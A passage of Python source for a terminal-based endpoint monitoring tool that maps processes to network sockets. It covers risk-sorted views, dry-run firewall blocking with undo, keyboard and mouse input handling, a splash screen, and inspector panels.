            if is_new:
                tags.append("NEW")
            if is_blk:
                tags.append("BLK")
            if sock.scenario_tag:
                tags.append(sock.scenario_tag.replace("DRILL-", ""))
            elif any(m in (proc.exe or "").lower() or m in (proc.cmdline or "").lower() for m in ("/tmp/", "/var/tmp/", "\\temp\\")):
                tags.append("TMP")
            rows.append(ConnectionRow(socket=sock, process=proc, ancestry=ancestry, chain_truncated=truncated, chain_cycle_detected=cycle, chain_preview=format_chain_preview(ancestry, sock, truncated=truncated), risk=risk, is_new=is_new, is_blocked=is_blk, tags=tags))

        self.pid_socket_counts = pid_counts
        self.all_rows = rows
        self.apply_filter_and_sort()

    def apply_filter_and_sort(self) -> None:
        q = self.filter_text.strip().lower()
        rows: List[ConnectionRow] = []
        for r in self.all_rows:
            if self.view_preset == "alerts" and r.risk.level not in ("CRIT", "HIGH", "MED"):
                continue
            if self.view_preset == "listeners" and r.socket.status != "LISTEN":
                continue
            if self.view_preset == "external" and r.risk.remote_cidr_class != "PUBLIC":
                continue
            if self.view_preset == "delta" and not (r.is_new or r.is_blocked):
                continue
            if q:
                haystack = " ".join([str(r.process.pid), r.process.name, r.process.exe, r.socket.proto, r.socket.status, r.socket.local_endpoint, r.socket.remote_endpoint, r.risk.level, r.risk.remote_cidr_class, r.chain_preview, " ".join(r.tags)]).lower()
                if q not in haystack:
                    continue
            rows.append(r)

        if self.sort_by == "pid":
            rows.sort(key=lambda r: (r.process.pid, -r.risk.score))
        elif self.sort_by == "name":
            rows.sort(key=lambda r: (r.process.name.lower(), -r.risk.score, r.process.pid))
        elif self.sort_by == "status":
            rows.sort(key=lambda r: (r.socket.status, -r.risk.score, r.process.pid))
        elif self.sort_by == "remote":
            rows.sort(key=lambda r: (r.socket.remote_ip, r.socket.remote_port, -r.risk.score))
        else:
            rows.sort(key=lambda r: (-r.risk.score, -int(r.is_new), r.process.pid, r.socket.local_port))
        self.filtered_rows = rows

    def enrich_row(self, row: ConnectionRow, force: bool = False) -> EnrichmentInfo:
        return self.enrichment_cache.enrich(row.process.exe, row.process.cmdline, force_refresh=force)

    def block_row(self, row: ConnectionRow) -> Tuple[bool, str]:
        ok, msg = self.firewall.apply_block(row.socket.remote_ip, row.socket.remote_port, row.socket.proto, practice_mode=(self.mode == "practice"))
        self.status_banner = msg
        self._sync_block_tags()
        return ok, msg

    def undo_block_for_row(self, row: Optional[ConnectionRow]) -> Tuple[bool, str]:
        ok, msg = self.firewall.undo_target(row.socket.remote_ip, row.socket.remote_port, row.socket.proto) if row is not None else self.firewall.undo_last()
        self.status_banner = msg
        self._sync_block_tags()
        return ok, msg

    def _sync_block_tags(self) -> None:
        for r in self.all_rows:
            r.is_blocked = self.firewall.is_blocked(r.socket.remote_ip, r.socket.remote_port, r.socket.proto)
            if r.is_blocked and "BLK" not in r.tags:
                r.tags.append("BLK")
            elif not r.is_blocked and "BLK" in r.tags:
                r.tags = [t for t in r.tags if t != "BLK"]


# ============================================================================
# 11. CROSS-PLATFORM TUI & STARTUP SPLASH ANIMATION
# ============================================================================

_MOUSE_SGR_RE = re.compile(r"\x1b\[<(\d+);(\d+);(\d+)([Mm])")
HJ_LOGO_LINES = [
    "██╗  ██╗     ██╗",
    "██║  ██║     ██║",
    "███████║     ██║",
    "██╔══██║██   ██║",
    "██║  ██║╚█████╔╝",
    "╚═╝  ╚═╝ ╚════╝ ",
]
HJ_LOGO_ASCII = ["|  |    |", "|__|    |", "|  | |  |", "|  | |__|"]


def clip_plain(text: str, width: int) -> str:
    if width <= 0:
        return ""
    if len(text) <= width:
        return text
    return text[:1] if width == 1 else text[: width - 1] + "…"


def pad_plain(text: str, width: int) -> str:
    clipped = clip_plain(text, width)
    return clipped + (" " * max(0, width - len(clipped)))


@dataclass
class BoxChars:
    tl: str; tr: str; bl: str; br: str; h: str; v: str


UNICODE_BOX = BoxChars("┌", "┐", "└", "┘", "─", "│")
ASCII_BOX = BoxChars("+", "+", "+", "+", "-", "|")


@dataclass
class StyledLine:
    plain: str
    ansi: str


class FrameBuffer:
    def __init__(self, width: int, height: int, palette: ThemePalette) -> None:
        self.width = max(40, width)
        self.height = max(14, height)
        self.palette = palette
        blank = " " * self.width
        self.rows: List[StyledLine] = [StyledLine(plain=blank, ansi=f"{palette.bg}{palette.fg}{blank}{palette.reset}") for _ in range(self.height)]

    def set_row(self, y: int, segments: List[Tuple[str, str]], base_bg: Optional[str] = None) -> None:
        if not (0 <= y < self.height):
            return
        bg = base_bg or self.palette.bg
        plain_parts: List[str] = []
        ansi_parts: List[str] = [bg]
        remaining = self.width
        for style, txt in segments:
            if remaining <= 0:
                break
            chunk = txt[:remaining]
            if not chunk:
                continue
            plain_parts.append(chunk)
            ansi_parts.append(f"{bg}{style}{chunk}")
            remaining -= len(chunk)
        if remaining > 0:
            pad = " " * remaining
            plain_parts.append(pad)
            ansi_parts.append(f"{bg}{self.palette.fg}{pad}")
        ansi_parts.append(self.palette.reset)
        plain = "".join(plain_parts)
        if len(plain) != self.width:
            plain = pad_plain(plain, self.width)
        self.rows[y] = StyledLine(plain=plain, ansi="".join(ansi_parts))

    def to_ansi_screen(self) -> str:
        out = ["\x1b[?2026h"]
        for idx, row in enumerate(self.rows, start=1):
            out.append(f"\x1b[{idx};1H{row.ansi}")
        out.append("\x1b[?2026l")
        return "".join(out)


class TerminalIO:
    def __init__(self, enable_mouse: bool = True) -> None:
        self.enable_mouse = enable_mouse
        self.is_windows = platform.system() == "Windows"
        self._orig_termios = None
        self._fd = None
        self._active = False
        self._event_queue: List[Tuple[str, object]] = []

    def __enter__(self) -> "TerminalIO":
        self.enter()
        return self

    def __exit__(self, *_args) -> None:
        self.exit()

    def enter(self) -> None:
        if self._active:
            return
        if self.is_windows:
            try:
                kernel32 = ctypes.windll.kernel32  # type: ignore[attr-defined]
                h_out = kernel32.GetStdHandle(-11)
                mode = ctypes.c_ulong()
                if kernel32.GetConsoleMode(h_out, ctypes.byref(mode)):
                    kernel32.SetConsoleMode(h_out, mode.value | 0x0004)
            except Exception:
                pass
        else:
            try:
                import termios
                import tty

                if sys.stdin.isatty():
                    self._fd = sys.stdin.fileno()
                    self._orig_termios = termios.tcgetattr(self._fd)
                    tty.setcbreak(self._fd)
            except Exception:
                self._orig_termios = None
        self._active = True
        seq = "\x1b[?1049h\x1b[?25l" + ("\x1b[?1000h\x1b[?1006h" if (self.enable_mouse and not self.is_windows) else "")
        sys.stdout.write(seq)
        sys.stdout.flush()

    def exit(self) -> None:
        if not self._active:
            return
        self._active = False
        try:
            sys.stdout.write("\x1b[?1000l\x1b[?1006l\x1b[?25h\x1b[?1049l\x1b[0m")
            sys.stdout.flush()
        except Exception:
            pass
        if not self.is_windows and self._orig_termios is not None and self._fd is not None:
            try:
                import termios

                termios.tcsetattr(self._fd, termios.TCSADRAIN, self._orig_termios)
            except Exception:
                pass
            self._orig_termios = None

    def read_event(self, timeout: float = 0.1) -> Optional[Tuple[str, object]]:
        if self._event_queue:
            return self._event_queue.pop(0)
        return self._read_windows(timeout) if self.is_windows else self._read_posix(timeout)

    def _read_windows(self, timeout: float) -> Optional[Tuple[str, object]]:
        import msvcrt  # type: ignore

        deadline = time.monotonic() + timeout
        while time.monotonic() < deadline:
            if msvcrt.kbhit():  # type: ignore[attr-defined]
                ch = msvcrt.getwch()  # type: ignore[attr-defined]
                if ch in ("\x00", "\xe0"):
                    ext = msvcrt.getwch()  # type: ignore[attr-defined]
                    return ("key", {"H": "UP", "P": "DOWN", "K": "LEFT", "M": "RIGHT", "I": "PGUP", "Q": "PGDN", "G": "HOME", "O": "END"}.get(ext, ""))
                if ch == "\r":
                    return ("key", "ENTER")
                if ch == "\x1b":
                    return ("key", "ESC")
                if ch in ("\x08", "\x7f"):
                    return ("key", "BACKSPACE")
                if ch == "\x03":
                    return ("key", "CTRL_C")
                return ("key", ch)
            time.sleep(0.02)
        return None

    def _read_posix(self, timeout: float) -> Optional[Tuple[str, object]]:
        import select

        if not sys.stdin.isatty():
            time.sleep(timeout)
            return None
        fd = sys.stdin.fileno()
        try:
            rlist, _, _ = select.select([fd], [], [], timeout)
        except InterruptedError:
            return None
        if not rlist:
            return None
        try:
            raw = os.read(fd, 256)
        except OSError:
            return ("key", "EOF")
        if not raw:
            return ("key", "EOF")
        self._parse_posix_stream(raw.decode("utf-8", errors="replace"))
        return self._event_queue.pop(0) if self._event_queue else None

    def _parse_posix_stream(self, s: str) -> None:
        special = {"\x1b[A": "UP", "\x1bOA": "UP", "\x1b[B": "DOWN", "\x1bOB": "DOWN", "\x1b[C": "RIGHT", "\x1bOC": "RIGHT", "\x1b[D": "LEFT", "\x1bOD": "LEFT", "\x1b[5~": "PGUP", "\x1b[6~": "PGDN", "\x1b[H": "HOME", "\x1b[F": "END", "\x1b[1~": "HOME", "\x1b[4~": "END"}
        i, n = 0, len(s)
        while i < n:
            if s[i] == "\x1b":
                m = _MOUSE_SGR_RE.match(s, i)
                if m:
                    btn, x, y, kind = int(m.group(1)), int(m.group(2)), int(m.group(3)), m.group(4)
                    if kind == "M":
                        self._event_queue.append(("mouse", (btn, x - 1, y - 1)))
                    i = m.end()
                    continue
                matched = False
                for seq, name in special.items():
                    if s.startswith(seq, i):
                        self._event_queue.append(("key", name))
                        i += len(seq)
                        matched = True
                        break
                if matched:
                    continue
                if i + 1 == n:
                    self._event_queue.append(("key", "ESC"))
                    i += 1
                    continue
                j = i + 1
                if j < n and s[j] in ("[", "O"):
                    j += 1
                    while j < n and not ("@" <= s[j] <= "~"):
                        j += 1
                    i = min(n, j + 1)
                else:
                    self._event_queue.append(("key", "ESC"))
                    i += 1
            else:
                ch = s[i]
                self._event_queue.append(("key", "ENTER" if ch in ("\r", "\n") else ("BACKSPACE" if ch in ("\x7f", "\x08") else ("CTRL_C" if ch == "\x03" else ch))))
                i += 1


class PulseTUI:
    def __init__(self, engine: PulseEngine, interval: float = 2.0, enable_mouse: bool = True, ascii_only: bool = False, show_splash: bool = True) -> None:
        self.engine = engine
        self.interval = max(0.5, interval)
        self.enable_mouse = enable_mouse
        self.ascii_only = ascii_only
        self.box = ASCII_BOX if ascii_only else UNICODE_BOX
        self.show_splash = show_splash
        self.selected_idx = 0
        self.scroll_offset = 0
        self.inspector_scroll = 0
        self.modal: Optional[str] = None
        self.filtering = False
        self.filter_draft = ""
        self._cached_enrichment: Dict[Tuple[int, str], EnrichmentInfo] = {}
        self._table_row_map: Dict[int, int] = {}
        self._table_x_bounds: Tuple[int, int] = (0, 80)
        self._inspector_bounds: Tuple[int, int, int, int] = (0, 0, 0, 0)
        self._top_hitboxes: List[Tuple[int, int, int, str]] = []
        self._footer_hitboxes: List[Tuple[int, int, str]] = []
        self._footer_y = 0
        self._last_click_time = 0.0
        self._last_click_row = -1

    def _get_size(self) -> Tuple[int, int]:
        sz = shutil.get_terminal_size((120, 34))
        return max(60, sz.columns), max(18, sz.lines)

    def render_splash_frame(self, width: int, height: int, step: int, total_steps: int) -> FrameBuffer:
        p = self.engine.theme.palette
        fb = FrameBuffer(width, height, p)
        logo = HJ_LOGO_ASCII if self.ascii_only else HJ_LOGO_LINES
        logo_h = len(logo)
        start_y = max(2, (height - (logo_h + 7)) // 2)
        reveal_lines = max(1, min(logo_h, int((step + 1) * logo_h / max(1, total_steps // 2))))

        for idx, line in enumerate(logo):
            if idx < reveal_lines:
                fb.set_row(start_y + idx, [(p.muted, " " * max(0, (width - len(line)) // 2)), (p.accent_bold, line)])

        name_text = "H I M A N S H U   S H A R M A"
        shown = max(1, int(len(name_text) * min(1.0, (step + 1) / max(1, total_steps - 2))))
        fb.set_row(start_y + logo_h + 1, [(p.muted, " " * max(0, (width - len(name_text)) // 2)), (p.fg, name_text[:shown])])

        sub = f"{__app_name__} v{__version__}  •  {__brand__}"
        if step >= 2:
            fb.set_row(start_y + logo_h + 3, [(p.muted, " " * max(0, (width - len(sub)) // 2)), (p.accent, sub)])

        bar_w = min(40, max(16, width - 16))
        filled = int(bar_w * (step + 1) / total_steps)
        bar = f"[{('#' if self.ascii_only else '━') * filled}{('-' if self.ascii_only else '─') * (bar_w - filled)}]"
        fb.set_row(start_y + logo_h + 5, [(p.muted, " " * max(0, (width - len(bar)) // 2)), (p.accent, bar)])

        hint = f"Theme: {self.engine.theme.label}  •  Mode: {self.engine.mode.upper()}  •  Press any key to skip"
        fb.set_row(height - 2, [(p.muted, " " * max(0, (width - len(hint)) // 2)), (p.faint, hint)])
        return fb

    def _play_splash(self, io: TerminalIO) -> None:
        for step in range(12):
            w, h = self._get_size()
            sys.stdout.write(self.render_splash_frame(w, h, step, 12).to_ansi_screen())
            sys.stdout.flush()
            ev = io.read_event(timeout=0.10)
            if ev is not None:
                if ev == ("key", "EOF"):
                    raise SystemExit(0)
                break

    def _selected_row(self) -> Optional[ConnectionRow]:
        rows = self.engine.filtered_rows
        if not rows:
            return None
        self.selected_idx = max(0, min(self.selected_idx, len(rows) - 1))
        return rows[self.selected_idx]

    def _get_enrichment(self, row: ConnectionRow, force: bool = False) -> EnrichmentInfo:
        ck = (row.process.pid, row.process.exe or row.process.name)
        if not force and ck in self._cached_enrichment:
            return self._cached_enrichment[ck]
        info = self.engine.enrich_row(row, force=force)
        if len(self._cached_enrichment) > 256:
            self._cached_enrichment.clear()
        self._cached_enrichment[ck] = info
        return info

    def _risk_style(self, level: str, p: ThemePalette) -> str:
        return p.crit if level == "CRIT" else (p.high if level == "HIGH" else (p.med if level == "MED" else p.low))

    def render(self, width: int, height: int) -> FrameBuffer:
        p, b = self.engine.theme.palette, self.box
        fb = FrameBuffer(width, height, p)
        snap, rows = self.engine.last_snapshot, self.engine.filtered_rows
        self.selected_idx = max(0, min(self.selected_idx, len(rows) - 1)) if rows else 0

        cov = snap.coverage if snap else "PARTIAL"
        cov_style = p.ok if cov == "FULL" else p.tag_warn
        mode_str = self.engine.mode.upper()
        mode_style = p.tag_new if mode_str == "PRACTICE" else p.accent_bold
        fw_str = "ENFORCE" if (self.engine.firewall.enforce and mode_str == "LIVE") else "DRY-RUN"
        fw_style = p.crit if fw_str == "ENFORCE" else p.ok
        state_str = "PAUSED" if self.engine.paused else "LIVE-SCAN"

        seg_badge, seg_title, seg_ver, seg_sep = " [HJ] ", f" {__app_name__} ", f"v{__version__} ", f"{b.v} "
        seg_mode, seg_cov, seg_fw, seg_theme = f"MODE:{mode_str} ", f"COV:{cov} ", f"FW:{fw_str} ", f"THEME:{self.engine.theme.label} "
        self._top_hitboxes = []
        x = 0
        self._top_hitboxes.append((0, x, x + len(seg_badge), "h"))
        x += len(seg_badge) + len(seg_title) + len(seg_ver) + len(seg_sep)
        self._top_hitboxes.append((0, x, x + len(seg_mode), "m"))
        x += len(seg_mode) + len(seg_sep) + len(seg_cov) + len(seg_sep) + len(seg_fw) + len(seg_sep)
        self._top_hitboxes.append((0, x, x + len(seg_theme), "t"))

        fb.set_row(0, [(p.badge_bg + p.badge_fg, seg_badge), (p.accent_bold, seg_title), (p.muted, seg_ver), (p.border, seg_sep), (p.muted, "MODE:"), (mode_style, f"{mode_str} "), (p.border, seg_sep), (p.muted, "COV:"), (cov_style, f"{cov} "), (p.border, seg_sep), (p.muted, "FW:"), (fw_style, f"{fw_str} "), (p.border, seg_sep), (p.muted, "THEME:"), (p.accent, f"{self.engine.theme.label} "), (p.border, seg_sep), (p.muted, f"RUN:{self.engine.workspace.run_id}")], base_bg=p.header_bg)

        counts = self.engine.summary_counts()
        view_lbl = f"VIEW:{self.engine.view_preset.upper()}"
        filt_note = f" | FILTER='{self.engine.filter_text}'" if self.engine.filter_text else ""
        stats_note = f"CRIT:{counts['crit']} HIGH:{counts['high']} LSN:{counts['listeners']} EXT:{counts['external']}"
        row1_author = f" {__author__} "
        self._top_hitboxes.append((1, len(row1_author) + 2, len(row1_author) + 2 + len(state_str), "p"))
        self._top_hitboxes.append((1, len(row1_author) + 4 + len(state_str), len(row1_author) + 4 + len(state_str) + len(view_lbl), "f"))

        fb.set_row(1, [(p.muted, row1_author), (p.border, seg_sep), (p.tag_warn if self.engine.paused else p.accent, state_str), (p.border, f" {b.v} "), (p.accent_bold, view_lbl), (p.muted, f"{filt_note} "), (p.border, seg_sep), (p.fg, stats_note), (p.border, f" {b.v} "), (cov_style, clip_plain(snap.backend if snap else "", max(8, width - 80)))], base_bg=p.header_bg)

        body_top, body_h = 2, max(8, (height - 2) - 2)
        self._footer_y = height - 2
        if self.modal == "help":
            self._render_help_modal(fb, body_top, body_h, width)
        elif self.modal == "detail":
            self._render_detail_modal(fb, body_top, body_h, width)
        elif self.modal == "confirm_block":
            self._render_confirm_modal(fb, body_top, body_h, width)
        elif width >= 106:
            lw = max(56, int(width * 0.58))
            self._render_split_horizontal(fb, body_top, body_h, lw, width - lw)
        else:
            th = max(6, body_h // 2)
            self._render_split_vertical(fb, body_top, th, body_h - th, width)

        diff = self.engine.last_diff
        banner_or_filter = f"FILTER: {self.filter_draft}_  (Enter=apply, Esc=cancel)" if self.filtering else self.engine.status_banner
        fb.set_row(height - 2, [(p.tag_new, f" +NEW:{diff.new_count:<3}"), (p.tag_warn, f" -CLOSED:{diff.closed_count:<3}"), (p.fg, f" CONN:{len(rows)}/{diff.total_count:<3}"), (p.tag_blk, f" BLK:{self.engine.firewall.active_count:<2} "), (p.border, f"{b.v} "), (p.accent_bold if self.filtering else p.muted, pad_plain(banner_or_filter, max(8, width - 51))), (p.faint, "  HJ")], base_bg=p.footer_bg)

        shortcuts = [("↑↓:Nav", "DOWN"), ("Enter:Detail", "ENTER"), ("/:Filter", "/"), ("f:View", "f"), ("b:Block", "b"), ("u:Undo", "u"), ("m:Mode", "m"), ("t:Theme", "t"), ("s:Sort", "s"), ("p:Pause", "p"), ("r:Refresh", "r"), ("h:Help", "h"), ("q:Quit", "q")]
        rail_segs: List[Tuple[str, str]] = [(p.muted, " ")]
        self._footer_hitboxes = []
        cx = 1
        for label, act in shortcuts:
            item = label + "  "
            if cx + len(item) > width - 4:
                break
            rail_segs.append((p.accent, label))
            rail_segs.append((p.muted, "  "))
            self._footer_hitboxes.append((cx, cx + len(label), act))
            cx += len(item)
        rail_segs.append((p.muted, " " * max(0, width - cx - 4)))
        rail_segs.append((p.faint, "HJ  "))
        fb.set_row(height - 1, rail_segs, base_bg=p.footer_bg)
        return fb

    def _build_table_lines(self, inner_w: int, inner_h: int) -> List[List[Tuple[str, str]]]:
        p, rows = self.engine.theme.palette, self.engine.filtered_rows
        lines: List[List[Tuple[str, str]]] = [[(p.accent_bold, pad_plain(f"{'RISK':<8} {'PID':<6} {'PROCESS':<15} {'STATUS':<11} {'TAGS':<9} {'CHAIN PREVIEW'}", inner_w))]]
        vis = max(1, inner_h - 1)
        if self.selected_idx < self.scroll_offset:
            self.scroll_offset = self.selected_idx
        elif self.selected_idx >= self.scroll_offset + vis:
            self.scroll_offset = self.selected_idx - vis + 1

        if not rows:
            lines.append([(p.muted, pad_plain("No connections match current filter/view.", inner_w))])
        else:
            for idx in range(self.scroll_offset, min(len(rows), self.scroll_offset + vis)):
                r = rows[idx]
                risk_txt = f"{r.risk.score:>2} {r.risk.level:<4} "
                pid_txt = f"{r.process.pid:<6} "
                proc_txt = f"{clip_plain(r.process.name, 14):<15} "
                stat_txt = f"{clip_plain(r.socket.status, 10):<11} "
                tags_txt = f"{clip_plain(','.join(r.tags[:2]) if r.tags else '-', 8):<9} "
                chain_txt = pad_plain(r.chain_preview, max(8, inner_w - (len(risk_txt) + len(pid_txt) + len(proc_txt) + len(stat_txt) + len(tags_txt))))
                if idx == self.selected_idx:
                    lines.append([(p.selected_bg + p.selected_fg, risk_txt + pid_txt + proc_txt + stat_txt + tags_txt + chain_txt)])
                else:
                    tstyle = p.tag_blk if r.is_blocked else (p.tag_new if r.is_new else p.muted)
                    lines.append([(self._risk_style(r.risk.level, p), risk_txt), (p.muted, pid_txt), (p.fg, proc_txt), (p.accent if r.socket.status == "LISTEN" else p.muted, stat_txt), (tstyle, tags_txt), (p.fg, chain_txt)])

        while len(lines) < inner_h:
            lines.append([(p.faint, (" " * (inner_w - 4)) + "HJ  " if (len(lines) == inner_h - 1 and inner_w >= 8) else " " * inner_w)])
        return lines

    def _build_inspector_lines(self, inner_w: int, inner_h: int) -> List[List[Tuple[str, str]]]:
        p, row = self.engine.theme.palette, self._selected_row()
        if row is None:
            lines = [[(p.muted, pad_plain("Select a connection row to inspect chain & forensics.", inner_w))]]
            while len(lines) < inner_h:
                lines.append([(p.faint, " " * inner_w)])
            return lines

        enr = self._get_enrichment(row)
        pid_socks = self.engine.pid_socket_counts.get(row.process.pid, 1)
        svc_name = identify_service(row.socket.remote_port if row.socket.remote_port > 0 else row.socket.local_port, row.socket.proto)
        fw_preview = None
        try:
            if row.socket.remote_ip not in ("*", "0.0.0.0", "::", "127.0.0.1", "::1"):
                fw_preview = self.engine.firewall.build_preview(row.socket.remote_ip, row.socket.remote_port, row.socket.proto)
        except ValueError:
            pass

        raw: List[Tuple[str, str]] = [
            (self._risk_style(row.risk.level, p), f"RISK {row.risk.score}/100 [{row.risk.level}]  MITRE: {', '.join(row.risk.mitre_tags) or 'None'}"),
            (p.accent_bold, f"PROC: {row.process.name} (PID {row.process.pid}, PPID {row.process.ppid}, User {row.process.username or '?'}, Sockets {pid_socks})"),
        ]
        chain_str = ("... -> " if row.chain_truncated else "") + " -> ".join(f"{x.name}({x.pid})" for x in row.ancestry) + (" [CYCLE-SAFE STOP]" if row.chain_cycle_detected else "")
        for wl in textwrap.wrap(f"CHAIN: {chain_str}", width=max(16, inner_w)):
            raw.append((p.fg, wl))
        raw.append((p.muted, f"LOCAL : {row.socket.local_endpoint} [{row.risk.local_cidr_class}]"))
        raw.append((p.fg, f"REMOTE: {row.socket.remote_endpoint} [{row.risk.remote_cidr_class}] ({row.socket.proto}/{row.socket.status} | {svc_name})"))
        if row.socket.scenario_note:
            for wl in textwrap.wrap(f"DRILL : {row.socket.scenario_note}", width=max(16, inner_w)):
                raw.append((p.tag_new, wl))
        raw.append((p.accent, "-- Risk Explanation --"))
        for rsn in row.risk.reasons:
            for wl in textwrap.wrap(f"• {rsn}", width=max(16, inner_w)):
                raw.append((p.fg, wl))
        raw.append((p.accent, "-- Lazy Binary & Cmdline Forensics --"))
        for wl in textwrap.wrap(f"BIN: {enr.exe_path}", width=max(16, inner_w)):
            raw.append((p.muted, wl))
        raw.append((p.muted, f"SHA256: {clip_plain(enr.sha256, max(10, inner_w - 8))}"))
        for wl in textwrap.wrap(f"SIG: {enr.sig_status} — {enr.sig_detail}", width=max(16, inner_w)):
            raw.append((p.ok if enr.sig_status in ("SIGNED", "VALID") else p.tag_warn, wl))
        for wl in textwrap.wrap(f"CMD: {enr.redacted_cmdline}", width=max(16, inner_w)):
            raw.append((p.fg, wl))
        raw.append((p.accent, "-- Containment Preview --"))
        if fw_preview:
            for wl in textwrap.wrap(fw_preview.preview_cmd, width=max(16, inner_w)):
                raw.append((p.tag_warn, wl))
        else:
            raw.append((p.muted, "No external remote endpoint (loopback/listener); outbound block N/A."))

        self.inspector_scroll = max(0, min(self.inspector_scroll, max(0, len(raw) - inner_h)))
        lines = [[(st, pad_plain(txt, inner_w))] for st, txt in raw[self.inspector_scroll : self.inspector_scroll + inner_h]]
        while len(lines) < inner_h:
            lines.append([(p.faint, (" " * (inner_w - 4)) + "HJ  " if (len(lines) == inner_h - 1 and inner_w >= 8) else " " * inner_w)])
        return lines

    def _render_split_horizontal(self, fb: FrameBuffer, top_y: int, body_h: int, left_w: int, right_w: int) -> None:
        p, b = self.engine.theme.palette, self.box
        liw, riw, ih = left_w - 2, right_w - 2, body_h - 2
        lt = f" CONNECTIONS & CHAINS ({len(self.engine.filtered_rows)}) [SORT:{self.engine.sort_by.upper()}] "
        rt = " INSPECTOR & FORENSICS ([ / ] scroll) "
        fb.set_row(top_y, [(p.border, b.tl + b.h), (p.accent_bold, clip_plain(lt, max(4, liw - 1))), (p.border, b.h * max(0, liw - 1 - len(lt)) + b.tr), (p.border, b.tl + b.h), (p.accent_bold, clip_plain(rt, max(4, riw - 1))), (p.border, b.h * max(0, riw - 1 - len(rt)) + b.tr)])
        t_lines, i_lines = self._build_table_lines(liw, ih), self._build_inspector_lines(riw, ih)
        self._table_x_bounds = (0, left_w - 1)
        self._inspector_bounds = (top_y + 1, top_y + ih, left_w, left_w + right_w - 1)
        self._table_row_map = {top_y + 2 + ri: self.scroll_offset + ri for ri in range(max(0, ih - 1))}
        for i in range(ih):
            fb.set_row(top_y + 1 + i, [(p.border, b.v)] + t_lines[i] + [(p.border, b.v), (p.border, b.v)] + i_lines[i] + [(p.border, b.v)])
        fb.set_row(top_y + body_h - 1, [(p.border, b.bl + (b.h * liw) + b.br), (p.border, b.bl + (b.h * riw) + b.br)])

    def _render_split_vertical(self, fb: FrameBuffer, top_y: int, top_h: int, bot_h: int, width: int) -> None:
        p, b, iw = self.engine.theme.palette, self.box, width - 2
        lt = f" CONNECTIONS & CHAINS ({len(self.engine.filtered_rows)}) [SORT:{self.engine.sort_by.upper()}] "
        fb.set_row(top_y, [(p.border, b.tl + b.h), (p.accent_bold, clip_plain(lt, max(4, iw - 1))), (p.border, b.h * max(0, iw - 1 - len(lt)) + b.tr)])
        tih = max(2, top_h - 2)
        t_lines = self._build_table_lines(iw, tih)
        self._table_x_bounds = (0, width - 1)
        self._table_row_map = {top_y + 2 + ri: self.scroll_offset + ri for ri in range(max(0, tih - 1))}
        for i in range(tih):
            fb.set_row(top_y + 1 + i, [(p.border, b.v)] + t_lines[i] + [(p.border, b.v)])
        fb.set_row(top_y + top_h - 1, [(p.border, b.bl + (b.h * iw) + b.br)])

        iy, it, iih = top_y + top_h, " INSPECTOR & FORENSICS ", max(2, bot_h - 2)
        fb.set_row(iy, [(p.border, b.tl + b.h), (p.accent_bold, clip_plain(it, max(4, iw - 1))), (p.border, b.h * max(0, iw - 1 - len(it)) + b.tr)])
        self._inspector_bounds = (iy + 1, iy + iih, 0, width - 1)
        i_lines = self._build_inspector_lines(iw, iih)
        for i in range(iih):
            fb.set_row(iy + 1 + i, [(p.border, b.v)] + i_lines[i] + [(p.border, b.v)])
        fb.set_row(iy + bot_h - 1, [(p.border, b.bl + (b.h * iw) + b.br)])

    def _render_box_overlay(self, fb: FrameBuffer, top_y: int, body_h: int, width: int, title: str, content: List[Tuple[str, str]]) -> None:
        p, b, iw = self.engine.theme.palette, self.box, width - 4
        fb.set_row(top_y, [(p.border, b.tl + b.h), (p.accent_bold, f" {title} "), (p.border, b.h * max(0, width - len(title) - 5) + b.tr)], base_bg=p.panel_bg)
        for i in range(body_h - 2):
            st, txt = content[i] if i < len(content) else (p.faint, "")
            fb.set_row(top_y + 1 + i, [(p.border, b.v + " "), (st, pad_plain(txt, iw)), (p.border, " " + b.v)], base_bg=p.panel_bg)
        fb.set_row(top_y + body_h - 1, [(p.border, b.bl + (b.h * (width - 2)) + b.br)], base_bg=p.panel_bg)

    def _render_help_modal(self, fb: FrameBuffer, top_y: int, body_h: int, width: int) -> None:
        p = self.engine.theme.palette
        self._render_box_overlay(fb, top_y, body_h, width, "HJ SOC PULSE — HELP & ARCHITECTURE", [
            (p.accent_bold, f"{__app_name__} v{__version__} — {__brand__} (Author: {__author__})"),
            (p.fg, "Local-first, zero-telemetry, ephemeral endpoint process-to-socket SOC TUI."),
            (p.muted, ""),
            (p.accent, "Navigation & Inspection:"),
            (p.fg, "  Up/Down, j/k, PgUp/PgDn, Home/End, Mouse Click/Wheel : Navigate & select row (Double-click = Detail)"),
            (p.fg, "  Enter | [ / ] | / | f | s : Detail | Scroll Inspector | Filter | View Preset | Sort"),
            (p.muted, ""),
            (p.accent, "Containment, Modes & Controls:"),
            (p.fg, "  b / u / U : Block selected endpoint (Dry-Run default) / Undo / Rollback all"),
            (p.fg, "  m / t / T : Toggle LIVE<->PRACTICE / Toggle Dark<->Light / Re-sync OS System Theme"),
            (p.fg, "  e / p / r / R : Force re-hash & sig check / Pause / Refresh / Clear cache & rescan"),
            (p.fg, "  h / q : Help / Quit cleanly (closing terminal window also exits & cleans up)"),
            (p.muted, ""),
            (p.tag_warn, "Press Esc, Enter, or h to close Help."),
        ])

    def _render_detail_modal(self, fb: FrameBuffer, top_y: int, body_h: int, width: int) -> None:
        p, row = self.engine.theme.palette, self._selected_row()
        if row is None:
            self.modal = None
            return
        enr = self._get_enrichment(row)
        svc = identify_service(row.socket.remote_port if row.socket.remote_port > 0 else row.socket.local_port, row.socket.proto)
        pid_socks = self.engine.pid_socket_counts.get(row.process.pid, 1)
        lines: List[Tuple[str, str]] = [
            (self._risk_style(row.risk.level, p), f"RISK SCORE: {row.risk.score}/100 ({row.risk.level})  |  MITRE: {', '.join(row.risk.mitre_tags) or 'None'}  |  SERVICE: {svc}"),
            (p.accent_bold, f"PROCESS ANCESTRY CHAIN (Root -> Leaf -> Socket | {pid_socks} total sockets for PID {row.process.pid}):"),
        ]
        for idx, anc in enumerate(row.ancestry):
            lines.append((p.fg, f"  {'  ' * min(idx, 6)}-> {anc.name} (PID={anc.pid}, PPID={anc.ppid}, User={anc.username or '?'})  [{anc.exe or 'no-exe'}]"))
        lines.extend([
            (p.fg, f"  Socket: {row.socket.proto}/{row.socket.family} {row.socket.local_endpoint} [{row.risk.local_cidr_class}] -> {row.socket.remote_endpoint} [{row.risk.remote_cidr_class}] ({row.socket.status})"),
            (p.muted, ""),
            (p.accent_bold, "FORENSICS & REDACTED CMDLINE:"),
            (p.muted, f"  Executable : {enr.exe_path}"),
            (p.muted, f"  SHA-256    : {enr.sha256}"),
            (p.ok if enr.sig_status in ("SIGNED", "VALID") else p.tag_warn, f"  Signature  : {enr.sig_status} — {enr.sig_detail}"),
        ])
